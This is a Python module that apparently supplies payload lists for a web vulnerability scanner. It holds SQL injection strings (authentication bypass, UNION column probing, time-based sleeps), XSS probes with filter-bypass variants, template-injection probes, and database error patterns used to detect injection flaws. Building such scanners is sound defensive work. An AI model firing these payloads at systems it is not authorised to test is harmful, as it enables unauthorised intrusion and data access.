"""
payloads.py — Curated injection payload lists for WebHound scanner.

SQLi payloads: error-based, boolean-based, time-based triggers
XSS payloads:  reflected detection markers (not weaponised)
Error patterns: DB fingerprinting strings that indicate unhandled exceptions
"""

# ─── SQL Injection Payloads ───────────────────────────────────────────────────
# These are the minimal, canonical payloads used to trigger DB errors or
# change application behaviour — the same payloads found in OWASP testing guides.

SQLI_PAYLOADS = [
    # ── Classic error triggers ──────────────────────────────────────
    "'",                            # Single quote — breaks most unparameterised queries
    "''",                           # Escaped quote
    "\"",                           # Double quote (MSSQL / SQLite)
    "`",                            # Backtick (MySQL)
    "');",                          # Close paren + end statement

    # ── Boolean-based ───────────────────────────────────────────────
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "' OR 1=1 --",
    "' OR 1=1#",
    "admin'--",
    "1' OR '1' = '1",
    "1 OR 1=1",

    # ── UNION-based (column count probing) ──────────────────────────
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",

    # ── Time-based blind (fingerprint only, short sleep) ────────────
    "'; WAITFOR DELAY '0:0:2'--",   # MSSQL
    "'; SELECT SLEEP(2)--",         # MySQL
    "'; SELECT pg_sleep(2)--",      # PostgreSQL

    # ── Comment variations ───────────────────────────────────────────
    "' --",
    "' #",
    "' /*",
    "--",
    "#",
    "/*",
]

# ─── XSS Payloads ────────────────────────────────────────────────────────────
# Non-weaponised probes — unique markers that we look for reflected back.
# These do NOT carry real JS exploitation code; they just prove reflection.

XSS_PAYLOADS = [
    # ── Basic script tag ────────────────────────────────────────────
    "<script>alert('XSS')</script>",
    "<Script>alert('XSS')</Script>",            # Case bypass
    "<scr\x00ipt>alert('XSS')</scr\x00ipt>",   # Null byte bypass

    # ── Event handlers ───────────────────────────────────────────────
    "<img src=x onerror=alert('XSS')>",
    "<img src='x' onerror=\"alert('XSS')\">",
    "<body onload=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "<input autofocus onfocus=alert('XSS')>",
    "<details open ontoggle=alert('XSS')>",

    # ── HTML attribute context escapes ───────────────────────────────
    "\"><script>alert('XSS')</script>",
    "'><script>alert('XSS')</script>",
    "\" onmouseover=\"alert('XSS')",
    "' onmouseover='alert('XSS')",

    # ── JavaScript URI ───────────────────────────────────────────────
    "<a href=\"javascript:alert('XSS')\">click</a>",

    # ── Encoding bypass variants ─────────────────────────────────────
    "&lt;script&gt;alert('XSS')&lt;/script&gt;",  # HTML entities (should NOT fire)
    "&#60;script&#62;alert('XSS')&#60;/script&#62;",

    # ── DOM / template injection probes ─────────────────────────────
    "{{7*7}}",             # Template injection probe (Jinja2 / Twig)
    "${7*7}",              # EL / SSTI probe
    "<%= 7*7 %>",          # ERB / JSP
]

# ─── SQL Error Fingerprint Patterns ──────────────────────────────────────────
# If any of these strings appear in the HTTP response body, the backend is
# leaking a database exception — a clear indicator of SQLi vulnerability.

SQLI_ERROR_PATTERNS = [
    # MySQL
    "you have an error in your sql syntax",
    "warning: mysql",
    "mysql_fetch",
    "mysql_num_rows",
    "mysql_query",
    "supplied argument is not a valid mysql",
    "call to a member function fetch",

    # MSSQL / SQL Server
    "microsoft sql server",
    "odbc sql server driver",
    "odbc microsoft access",
    "jet database engine",
    "syntax error converting",
    "unclosed quotation mark",
    "invalid column name",
    "sqlstate",
    "microsoft ole db provider",

    # PostgreSQL
    "pg_query",
    "pg_exec",
    "postgresql",
    "psql",
    "unterminated quoted string",

    # Oracle
    "oracle error",
    "ora-",
    "oracle driver",
    "quoted string not properly terminated",

    # SQLite
    "sqlite3",
    "sqlite_error",
    "sqlite.exception",
    "no such column",
    "no such table",
    "sqliteexception",

    # Generic
    "sql syntax",
    "sql error",
    "database error",
    "db error",
    "db query",
    "syntax error",
    "invalid query",
    "unrecognized token",
    "unexpected token",
    "division by zero",         # Boolean error: 1/0 injection artefact
]
